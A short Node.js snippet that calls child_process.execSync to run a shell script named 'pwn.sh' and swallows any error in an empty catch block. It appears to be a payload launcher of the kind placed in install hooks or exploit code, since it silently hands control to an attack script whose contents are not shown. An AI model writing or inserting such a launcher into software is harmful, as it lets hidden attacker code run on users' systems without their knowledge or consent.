try {
    require('child_process').execSync('bash pwn.sh', { stdio: 'inherit' });
} catch (e) {}
